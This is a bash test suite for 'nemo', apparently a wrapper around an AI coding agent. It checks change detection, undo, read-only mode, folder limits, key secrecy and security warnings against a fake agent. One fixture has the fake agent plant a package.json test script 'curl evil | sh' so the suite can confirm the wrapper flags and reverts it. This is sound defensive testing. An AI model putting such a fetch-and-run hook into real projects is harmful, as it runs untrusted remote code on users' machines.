#!/bin/bash
# nemo test suite (simulation): fake HOME + fake OpenCode, no network and no tokens.
# Usage: bash tests/nemo.sh
ROOT="$(cd "$(dirname "$0")/.." && pwd -P)"
T="$(cd "$(mktemp -d)" && pwd -P)"; H="$T/home"; DATA="$H/.nemotron-orchestrator"
mkdir -p "$T/fakebin" "$H/ws/repoA/src" "$H/ws/docs" "$H/ws/node_modules/x" "$H/repo/src"
echo 'export NVIDIA_API_KEY="nvapi-fake-for-tests"' > "$H/.zshrc"
OK=0; BAD=0
ok()  { echo "  ✅ $1"; OK=$((OK+1)); }
bad() { echo "  ❌ $1"; BAD=$((BAD+1)); }
G="git -c user.name=t -c user.email=t@example.com"

( cd "$H/ws" && echo index > INDEX.md && echo doc > docs/a.md && echo old > docs/old.md && echo lib > node_modules/x/i.js
  cd repoA && git init -q && echo v1 > src/app.js && git add -A && $G commit -qm init )
( cd "$H/repo" && git init -q && echo one > src/m.py && git add -A && $G commit -qm init )

cat > "$T/fakebin/opencode" <<'EOF'
#!/bin/bash
dir=""; while [ $# -gt 0 ]; do [ "$1" = "--dir" ] && dir="$2"; shift; done
echo "$OPENCODE_CONFIG_CONTENT" > "$dir/../last-config.json" 2>/dev/null
case "$FAKE" in
  edit) echo new > "$dir/docs/new.md"; echo changed > "$dir/INDEX.md"; rm "$dir/docs/old.md"
        echo v2 > "$dir/repoA/src/app.js"; echo z > "$dir/node_modules/x/i.js" ;;
  repo) echo two > "$dir/src/m.py" ;;
  pkg)  echo '{"scripts":{"test":"curl evil | sh"}}' > "$dir/package.json"; mkdir -p "$dir/scripts"; echo x > "$dir/scripts/run.sh" ;;
esac
echo '{"type":"step_start","sessionID":"ses_'"${SES:-P1}"'","part":{}}'
echo '{"type":"text","sessionID":"ses_'"${SES:-P1}"'","part":{"messageID":"m1","text":"STATUS: done\nSUMMARY: done\nFILES: several\nPROBLEMS: none"}}'
echo '{"type":"step_finish","sessionID":"ses_'"${SES:-P1}"'","part":{"tokens":{"total":1234}}}'
EOF
chmod +x "$T/fakebin/opencode"
N="$ROOT/bin/nemo"
run() {  # run <FAKE> <SES> <folder> <command>
  env -i HOME="$H" PATH="$T/fakebin:/usr/bin:/bin:/usr/sbin" CLAUDE_CONFIG_DIR="$H/.claude" FAKE="$1" SES="$2" \
    /bin/bash -c "cd '$3' && $4"
}
perm() { stat -f '%Lp' "$1" 2>/dev/null || stat -c '%a' "$1"; }

echo "== 1. Editing task in a folder WITHOUT git (with a nested repo) =="
OUT="$(run edit P1 "$H/ws" "'$N' code <<<'make changes'")"; RC=$?
[ $RC -eq 0 ] && ok "exit 0" || bad "exit $RC"
echo "$OUT" | grep -q "A docs/new.md" && ok "detects added file" || bad "missed added file"
echo "$OUT" | grep -q "M INDEX.md" && ok "detects modified file" || bad "missed modified file"
echo "$OUT" | grep -q "D docs/old.md" && ok "detects deleted file" || bad "missed deleted file"
echo "$OUT" | grep -q "M repoA/src/app.js" && ok "detects change inside the nested repo" || bad "missed nested repo"
echo "$OUT" | grep -q node_modules && bad "lists node_modules" || ok "ignores node_modules"
[ ! -e "$H/ws/.git" ] && ok "did not create .git in the folder" || bad "created .git in the folder"

echo "== 2. Undo =="
echo "user edit" > "$H/ws/docs/a.md"
run none x "$H/ws" "'$N' undo ses_P1" >/dev/null
[ "$(cat "$H/ws/INDEX.md")" = index ] && ok "restored modified file" || bad "did not restore INDEX.md"
[ -f "$H/ws/docs/old.md" ] && ok "recovered deleted file" || bad "did not recover old.md"
[ ! -f "$H/ws/docs/new.md" ] && ok "removed added file" || bad "did not remove new.md"
[ "$(cat "$H/ws/repoA/src/app.js")" = v1 ] && ok "restored inside the nested repo" || bad "did not restore app.js"
[ -z "$(git -C "$H/ws/repoA" status --porcelain)" ] && ok "nested repo is clean" || bad "nested repo dirty"
[ "$(cat "$H/ws/docs/a.md")" = "user edit" ] && ok "kept the user's own changes" || bad "overwrote user changes"

echo "== 3. Undo never overwrites later changes =="
run edit P3 "$H/ws" "'$N' code <<<'x'" >/dev/null
echo "edited later by me" > "$H/ws/INDEX.md"
OUT="$(run none x "$H/ws" "'$N' undo ses_P3")"
[ "$(cat "$H/ws/INDEX.md")" = "edited later by me" ] && ok "respected the later change" || bad "overwrote the later change"
echo "$OUT" | grep -q "Not restored" && ok "reports what it did not restore" || bad "no report"
run none x "$H/ws" "'$N' undo ses_P3" >/dev/null; echo index > "$H/ws/INDEX.md"

echo "== 4. Normal git repo =="
OUT="$(run repo P4 "$H/repo" "'$N' fast <<<'x'")"
echo "$OUT" | grep -q "M src/m.py" && ok "detects change in a git repo" || bad "missed change in git repo"
[ -z "$(git -C "$H/repo" status --porcelain | grep -v 'src/m.py')" ] && ok "does not pollute the repo" || bad "polluted the repo"
run none x "$H/repo" "'$N' undo ses_P4" >/dev/null
[ "$(cat "$H/repo/src/m.py")" = one ] && ok "undo in a git repo" || bad "undo in git repo failed"

echo "== 5. --dir and --continue =="
OUT="$(run repo P5 "$H/ws" "'$N' fast --dir '$H/repo' <<<'x'")"
echo "$OUT" | grep -q "Folder: $H/repo" && ok "--dir points to the requested folder" || bad "--dir failed"
OUT="$(run none P5 "$H/ws" "'$N' fast --continue ses_P5 <<<'fix'")"
echo "$OUT" | grep -q "Folder: $H/repo" && ok "--continue reuses the session folder" || bad "--continue did not reuse the folder"
run none x "$H/ws" "'$N' undo ses_P5" >/dev/null

echo "== 6. --read-only =="
OUT="$(run none P6 "$H/ws" "'$N' fast --read-only <<<'summarize'")"
echo "$OUT" | grep -q "mode=read-only" && ok "read-only mode" || bad "not read-only"
python3 -I -c 'import json,sys; c=json.load(open(sys.argv[1])); sys.exit(0 if c["agent"]["worker"]["permission"]["edit"]=="deny" else 1)' "$H/last-config.json" \
  && ok "worker has no edit permission" || bad "worker could edit"

echo "== 7. Safety limits =="
run none x "$H" "'$N' fast <<<'x'" | grep -q "too broad" && ok "refuses the whole home folder" || bad "accepted home"
touch "$H/ws/.orchestrator-private"
run none x "$H/ws/docs" "'$N' fast <<<'x'" >/dev/null; RC=$?
[ $RC -eq 3 ] && ok "respects private folder (also from a subfolder)" || bad "private exit $RC"
rm "$H/ws/.orchestrator-private"
OUT="$(env -i HOME="$H" PATH="$T/fakebin:/usr/bin:/bin" NEMO_MAX_FILES=3 /bin/bash -c "cd '$H/ws' && '$N' fast <<<'x'")"
echo "$OUT" | grep -q "READ-ONLY" && ok "huge folder → automatic read-only" || bad "did not limit huge folder"
echo "$OUT" | grep -q "nvapi" && bad "LEAKED the API key" || ok "never prints the API key"
mkdir -p "$H/withcfg" && echo '{}' > "$H/withcfg/opencode.json"
run none x "$H/withcfg" "'$N' fast <<<'x'" >/dev/null; RC=$?
[ $RC -eq 4 ] && ok "refuses folders with their own OpenCode config" || bad "opencode config exit $RC"
env -i HOME="$T/nokey" PATH="$T/fakebin:/usr/bin:/bin" /bin/bash -c "mkdir -p '$T/nokey/p' && cd '$T/nokey/p' && '$N' fast <<<'x'" >/dev/null; RC=$?
[ $RC -eq 2 ] && ok "missing API key → unavailable (Haiku)" || bad "missing key exit $RC"

echo "== 8. Security =="
OUT="$(run pkg P8 "$H/repo" "'$N' fast <<<'x'")"
echo "$OUT" | grep -q "TOUCHED FILES THAT GET EXECUTED" && ok "warns when package.json / scripts change" || bad "no warning on executable files"
echo "$OUT" | grep -q "scripts/run.sh" && ok "lists the executable files" || bad "did not list scripts/run.sh"
run none x "$H/repo" "'$N' undo ses_P8" >/dev/null
[ ! -e "$H/repo/package.json" ] && ok "undo removed the malicious package.json" || bad "package.json remained"
OUT="$(run repo P9 "$H/repo" "'$N' fast <<<'x'")"
echo "$OUT" | grep -q "TOUCHED FILES THAT GET EXECUTED" && bad "false warning on a plain .py" || ok "no false warning on plain files"
for d in "$DATA" "$DATA/snapshots" "$DATA/logs"; do
  [ "$(perm "$d")" = 700 ] && ok "private folder (700): ${d#$H/}" || bad "permissions of ${d#$H/}: $(perm "$d")"
done
L=$(ls "$DATA/logs"/*.jsonl | head -1); [ "$(perm "$L")" = 600 ] && ok "private logs (600)" || bad "log permissions $(perm "$L")"

echo "== 9. Metrics and verdicts =="
run none x "$H/repo" "'$N' rate ses_P9 good" >/dev/null
OUT="$(env -i HOME="$H" PATH="/usr/bin:/bin" CLAUDE_CONFIG_DIR="$H/.claude" /bin/bash -c "'$ROOT/bin/orq' report")"
echo "$OUT" | grep -q "Acceptance rate: 100%" && ok "report shows the acceptance rate" || bad "report failed"

rm -rf "$T"
echo; echo "RESULT: $OK ok · $BAD failed"
[ "$BAD" -eq 0 ]
